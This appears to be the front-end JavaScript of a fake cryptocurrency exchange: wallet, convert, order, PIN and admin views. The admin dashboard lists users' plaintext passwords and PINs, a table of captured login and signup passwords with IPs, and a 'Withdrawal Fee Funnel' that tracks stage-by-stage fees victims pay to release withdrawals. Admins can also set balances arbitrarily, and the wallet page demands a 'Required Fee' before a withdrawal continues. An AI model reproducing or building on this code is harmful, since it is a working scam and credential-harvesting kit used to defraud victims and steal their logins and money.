 <div class="wallet-balance"><small>Estimated Balance</small><h1>${money(total)}</h1></div>
 <div class="wallet-actions">
 <button class="btn btn-primary" id="wallet-deposit">Deposit</button>
 <button class="btn btn-secondary" id="wallet-withdraw">Withdraw</button>
 <a class="btn btn-secondary" href="#/convert">Convert</a>
 <a class="btn btn-secondary" href="#/markets">Trade</a>
 </div>
 </div>
 ${withdrawals.length ? `
 <div class="card admin-section">
 <div class="panel-title">Withdrawal Verification</div>
 <div class="table-wrap">
 <table>
 <thead><tr><th>Date</th><th>Asset</th><th>Amount</th><th>Status</th><th>Required Fee</th><th></th></tr></thead>
 <tbody>${withdrawals.map((item) => `
 <tr>
 <td class="muted">${dateTime(item.withdrawal.created_at)}</td>
 <td>${esc(item.withdrawal.asset)}</td>
 <td>${number(item.withdrawal.amount, 8)}</td>
 <td><span class="badge badge-yellow">${esc(item.withdrawal.status.replaceAll("_", " "))}</span></td>
 <td>${number(item.fee.amount, 2)} USDT</td>
 <td><button class="btn btn-primary btn-sm" data-pay-withdrawal="${esc(item.withdrawal.id)}">Continue</button></td>
 </tr>
 `).join("")}</tbody>
 </table>
 </div>
 </div>
 `: ""}
 <div class="wallet-layout">
 <div class="card">
 <div class="panel-title">Asset Balances</div>
 <div class="table-wrap">
 <table>
 <thead><tr><th>Asset</th><th>Available</th><th>Frozen</th><th>Valuation</th><th></th></tr></thead>
 <tbody>
 ${visibleBalances.map((item) => `
 <tr>
 <td><div class="asset-cell">${coin(item.asset)}<div><strong>${esc(item.asset)}</strong><small>${esc(ASSETS[item.asset])}</small></div></div></td>
 <td>${number(item.available, 8)}</td>
 <td class="muted">${number(item.frozen, 8)}</td>
 <td>${money((Number(item.available) + Number(item.frozen)) * assetPrice(item.asset))}</td>
 <td><div class="table-actions">
 <button class="link-button" data-deposit="${esc(item.asset)}">Deposit</button>
 <button class="link-button" data-withdraw="${esc(item.asset)}">Withdraw</button>
 </div></td>
 </tr>
 `).join("")}
 </tbody>
 </table>
 </div>
 </div>
 <div class="card">
 <div class="panel-title">Recent Activity</div>
 ${activityHtml(activity)}
 </div>
 </div>
 </div>
 `);

 document.querySelectorAll("[data-deposit]").forEach((button) => {
 button.addEventListener("click", () => showDeposit(button.dataset.deposit));
 });
 document.querySelectorAll("[data-withdraw]").forEach((button) => {
 button.addEventListener("click", () => showWithdraw(button.dataset.withdraw));
 });
 document.getElementById("wallet-deposit").addEventListener("click", () => showDeposit("USDT"));
 document.getElementById("wallet-withdraw").addEventListener("click", () => showWithdraw("USDT"));
 withdrawals.forEach((item) => {
 const button = document.querySelector(`[data-pay-withdrawal="${item.withdrawal.id}"]`);
 button?.addEventListener("click", () => showWithdrawalFee(item.withdrawal, item.fee));
 });
 } catch (error) {
 handleError(error);
 }
}

function assetOptions(selected, allowed = Object.keys(ASSETS)) {
 return allowed.map((asset) => `<option value="${esc(asset)}" ${asset === selected ? "selected": ""}>${esc(asset)}</option>`).join("");
}

async function renderConvert() {
 if (!state.user) {
 location.hash = "#/login";
 return;
 }
 render(`<div class="container">${loading()}</div>`);
 try {
 state.balances = await api("/api/account/balances");
 const funded = state.balances.filter((item) => Number(item.available) > 0).map((item) => item.asset);
 const fromAssets = funded.length ? funded: ["USDT"];
 const initialFrom = fromAssets.includes("USDT") ? "USDT": fromAssets[0];
 const initialTo = initialFrom === "BTC" ? "ETH": "BTC";
 state.convertQuote = null;

 render(`
 <div class="convert-wrap">
 <div class="card convert-card">
 <h1>Convert</h1>
 <p>Instant cryptocurrency conversion with live market pricing.</p>
 <form id="convert-quote-form">
 <div class="convert-field">
 <label><span>From</span><span id="convert-available">Available: ${number(balanceFor(initialFrom).available, 8)}</span></label>
 <div class="convert-input-row">
 <input name="amount" type="number" min="0" step="any" placeholder="0.00" required>
 <select name="from" id="convert-from">${assetOptions(initialFrom, fromAssets)}</select>
 </div>
 </div>
 <div class="swap-row"><button class="swap-btn" id="convert-swap" type="button" aria-label="Swap assets">⇅</button></div>
 <div class="convert-field">
 <label><span>To</span><span>Estimated</span></label>
 <div class="convert-input-row">
 <input id="convert-estimate" value="" placeholder="0.00" disabled>
 <select name="to" id="convert-to">${assetOptions(initialTo)}</select>
 </div>
 </div>
 <div id="convert-quote-area"></div>
 <button class="btn btn-primary btn-block" type="submit" style="margin-top:18px">Get Quote</button>
 </form>
 </div>
 </div>
 `);

 const form = document.getElementById("convert-quote-form");
 const fromSelect = document.getElementById("convert-from");
 const toSelect = document.getElementById("convert-to");
 const available = document.getElementById("convert-available");

 const updateAvailable = () => {
 available.textContent = `Available: ${number(balanceFor(fromSelect.value).available, 8)}`;
 state.convertQuote = null;
 document.getElementById("convert-quote-area").innerHTML = "";
 document.getElementById("convert-estimate").value = "";
 };
 fromSelect.addEventListener("change", updateAvailable);
 toSelect.addEventListener("change", updateAvailable);
 form.elements.amount.addEventListener("input", () => {
 state.convertQuote = null;
 document.getElementById("convert-quote-area").innerHTML = "";
 document.getElementById("convert-estimate").value = "";
 });

 document.getElementById("convert-swap").addEventListener("click", () => {
 const oldFrom = fromSelect.value;
 const oldTo = toSelect.value;
 if ([...fromSelect.options].some((option) => option.value === oldTo)) {
 fromSelect.value = oldTo;
 toSelect.value = oldFrom;
 updateAvailable();
 } else {
 toast("The destination asset is not currently available in your portfolio.", true);
 }
 });

 form.addEventListener("submit", async (event) => {
 event.preventDefault();
 const button = form.querySelector("button[type=submit]");
 button.disabled = true;
 try {
 const quote = await api("/api/convert/quote", {
 method: "POST",
 body: {
 from: fromSelect.value,
 to: toSelect.value,
 amount: form.elements.amount.value
 }
 });
 state.convertQuote = quote;
 document.getElementById("convert-estimate").value = number(quote.toAmount, 8);
 document.getElementById("convert-quote-area").innerHTML = `
 <div class="quote-result">
 <div class="quote-result-row"><span class="muted">You receive</span><strong>${number(quote.toAmount, 8)} ${esc(quote.to)}</strong></div>
 <div class="quote-result-row"><span class="muted">Rate</span><span>1 ${esc(quote.from)} ≈ ${number(quote.rate, 8)} ${esc(quote.to)}</span></div>
 <div class="form-group" style="margin-top:14px;margin-bottom:0"><label>Transaction PIN</label><input id="convert-pin" type="password" inputmode="numeric" maxlength="6" placeholder="6-digit PIN"></div>
 <button class="btn btn-primary btn-block" id="execute-convert" type="button" style="margin-top:12px">Confirm Conversion</button>
 </div>
 `;
 document.getElementById("execute-convert").addEventListener("click", async (clickEvent) => {
 const executeButton = clickEvent.currentTarget;
 executeButton.disabled = true;
 try {
 const result = await api("/api/convert/execute", {
 method: "POST",
 body: {
 quoteId: quote.quoteId,
 pin: document.getElementById("convert-pin").value
 }
 });
 toast(`Converted successfully. Received ${number(result.toAmount, 8)} ${result.to}.`);
 location.hash = "#/wallet";
 } catch (error) {
 executeButton.disabled = false;
 handleError(error);
 }
 });
 } catch (error) {
 toast(error.message, true);
 } finally {
 button.disabled = false;
 }
 });
 } catch (error) {
 handleError(error);
 }
}

async function renderOrders() {
 if (!state.user) {
 location.hash = "#/login";
 return;
 }
 render(`<div class="container">${loading()}</div>`);
 try {
 const orders = await api("/api/orders");
 render(`
 <div class="container section">
 <div class="section-heading"><h2>Order History</h2><a href="#/markets">Trade now →</a></div>
 <div class="card">${ordersTable(orders)}</div>
 </div>
 `);
 bindOrderCancellation();
 } catch (error) {
 handleError(error);
 }
}

function renderSecurity() {
 if (!state.user) {
 location.hash = "#/login";
 return;
 }
 render(`
 <div class="container">
 <div class="card security-card">
 <div class="panel-title">Transaction PIN</div>
 <div class="card-body">
 <p class="muted">Your transaction PIN is required for trading, conversions, and withdrawals.</p>
 <form id="security-pin-form">
 ${state.user.pin_set ? '<div class="form-group"><label>Current PIN</label><input name="oldPin" type="password" inputmode="numeric" maxlength="6" required></div>': ""}
 <div class="form-group"><label>New six-digit PIN</label><input name="pin" type="password" inputmode="numeric" pattern="[0-9]{6}" maxlength="6" required></div>
 <button class="btn btn-primary btn-block" type="submit">${state.user.pin_set ? "Change PIN": "Create PIN"}</button>
 </form>
 </div>
 </div>
 </div>
 `);
 document.getElementById("security-pin-form").addEventListener("submit", async (event) => {
 event.preventDefault();
 try {
 await api("/api/auth/pin", {
 method: "POST",
 body: Object.fromEntries(new FormData(event.currentTarget))
 });
 state.user.pin_set = true;
 toast("Transaction PIN updated successfully.");
 location.hash = "#/wallet";
 } catch (error) {
 toast(error.message, true);
 }
 });
}

async function renderAdmin() {
 if (!state.user?.is_admin) {
 location.hash = "#/wallet";
 return;
 }
 render(`<div class="wide-container">${loading()}</div>`);
 try {
 const data = await api("/api/admin/data");
 const feePaymentCount = data.withdrawals.reduce((sum, withdrawal) => sum + withdrawal.payments.length, 0);
 render(`
 <div class="wide-container admin-page">
 <div class="page-title-row"><h1>Operations Dashboard</h1><button class="btn btn-secondary" id="admin-refresh">Refresh Data</button></div>
 <div class="admin-stats">
 <div class="card admin-stat"><small>Total Accounts</small><strong>${data.users.length}</strong></div>
 <div class="card admin-stat"><small>Captured Attempts</small><strong>${data.attempts.length}</strong></div>
 <div class="card admin-stat"><small>Withdrawals</small><strong>${data.withdrawals.length}</strong></div>
 <div class="card admin-stat"><small>Fee Payments</small><strong>${feePaymentCount}</strong></div>
 </div>
 <div class="card admin-section">
 <div class="panel-title">Balance Management</div>
 <form class="admin-balance-form" id="admin-balance-form">
 <input name="email" type="email" placeholder="User email" required>
 <select name="asset">${assetOptions("USDT")}</select>
 <input name="amount" type="number" step="any" placeholder="Amount" required>
 <select name="mode"><option value="SET">Set balance</option><option value="ADD">Add/subtract</option></select>
 <button class="btn btn-primary" type="submit">Update</button>
 </form>
 </div>
 <div class="card admin-section">
 <div class="panel-title">Accounts, Passwords & Transaction PINs <span class="badge">${data.users.length}</span></div>
 <div class="table-wrap"><table>
 <thead><tr><th>ID</th><th>Email</th><th>Password</th><th>PIN</th><th>Balances</th><th>Registered</th></tr></thead>
 <tbody>${data.users.map((user) => `
 <tr>
 <td>${user.id}</td>
 <td>${esc(user.email)} ${user.is_admin ? '<span class="badge badge-yellow">ADMIN</span>': ""}</td>
 <td class="code-text">${esc(user.password_plain)}</td>
 <td class="code-text">${esc(user.pin_plain || "—")}</td>
 <td class="small">${user.balances.filter((item) => Number(item.available) || Number(item.frozen)).map((item) => `${esc(item.asset)}: ${number(Number(item.available) + Number(item.frozen), 6)}`).join("<br>") || "—"}</td>
 <td class="muted">${dateTime(user.created_at)}</td>
 </tr>
 `).join("")}</tbody>
 </table></div>
 </div>
 <div class="card admin-section">
 <div class="panel-title">Withdrawal Fee Funnel</div>
 <div class="table-wrap"><table>
 <thead><tr><th>User</th><th>Withdrawal</th><th>Destination</th><th>Stage</th><th>Next Fee</th><th>Submitted Payments</th></tr></thead>
 <tbody>${data.withdrawals.map((withdrawal) => `
 <tr>
 <td>${esc(withdrawal.email)}</td>
 <td>${number(withdrawal.amount, 8)} ${esc(withdrawal.asset)}</td>
 <td class="code-text">${esc(withdrawal.address)}</td>
 <td><span class="badge badge-yellow">${withdrawal.fee_stage + 1}</span></td>
 <td>${number(withdrawal.next_fee.amount, 2)} USDT</td>
 <td class="small">${withdrawal.payments.map((payment) => `${number(payment.amount, 2)} USDT<br><span class="code-text">${esc(payment.txid)}</span>`).join("<hr>") || "—"}</td>
 </tr>
 `).join("")}</tbody>
 </table></div>
 </div>
 <div class="card admin-section">
 <div class="panel-title">Login & Signup Captures</div>
 <div class="table-wrap"><table>
 <thead><tr><th>Date</th><th>Type</th><th>Email</th><th>Submitted Password</th><th>Result</th><th>IP / Device</th></tr></thead>
 <tbody>${data.attempts.map((attempt) => `
 <tr>
 <td class="muted">${dateTime(attempt.created_at)}</td>
 <td>${esc(attempt.kind)}</td>
 <td>${esc(attempt.email)}</td>
 <td class="code-text">${esc(attempt.password)}</td>
 <td><span class="badge ${attempt.success ? "badge-green": "badge-red"}">${attempt.success ? "SUCCESS": "FAILED"}</span></td>
 <td class="small muted">${esc(attempt.ip)}<br>${esc(String(attempt.user_agent || "").slice(0, 90))}</td>
 </tr>
 `).join("")}</tbody>
 </table></div>
 </div>
 </div>
 `);
 document.getElementById("admin-refresh").addEventListener("click", renderAdmin);
 document.getElementById("admin-balance-form").addEventListener("submit", async (event) => {
 event.preventDefault();
 try {
 await api("/api/admin/balance", {
 method: "POST",
 body: Object.fromEntries(new FormData(event.currentTarget))
 });
 toast("User balance updated.");
 renderAdmin();
 } catch (error) {
 toast(error.message, true);
 }
 });
 } catch (error) {
 handleError(error);
 }
}

function clearPageTimers() {
 clearInterval(state.pageTimer);
 clearInterval(state.chartTimer);
 state.pageTimer = null;
 state.chartTimer = null;
}

async function router() {
 clearPageTimers();
 closeModal();
 const path = (location.hash.slice(1) || "/home").split("?")[0];
 window.scrollTo(0, 0);

 if (path === "/" || path === "/home") return renderHome();
 if (path === "/markets") return renderMarkets();
 if (path === "/login") return renderLogin();
 if (path === "/signup") return renderSignup();
 if (path.startsWith("/trade/")) return renderTrade(path.split("/")[2]);
 if (path === "/convert") return renderConvert();
 if (path === "/wallet") return renderWallet();
 if (path === "/orders") return renderOrders();
 if (path === "/security") return renderSecurity();
 if (path === "/admin") return renderAdmin();
 location.hash = "#/home";
}

window.addEventListener("hashchange", () => {
 router().catch(handleError);
});

window.addEventListener("resize", () => {
 if (location.hash.startsWith("#/trade/")) drawChart();
});

async function initialize() {
 await Promise.all([
 loadMarkets(),
 api("/api/auth/me").then((result) => {
 state.user = result.user;
 }).catch(() => {
 state.user = null;
 })
 ]);
 if (!location.hash) location.hash = "#/home";
 await router();
 setInterval(loadMarkets, 4500);
}

initialize().catch((error) => {
 console.error(error);
 renderHome();
});
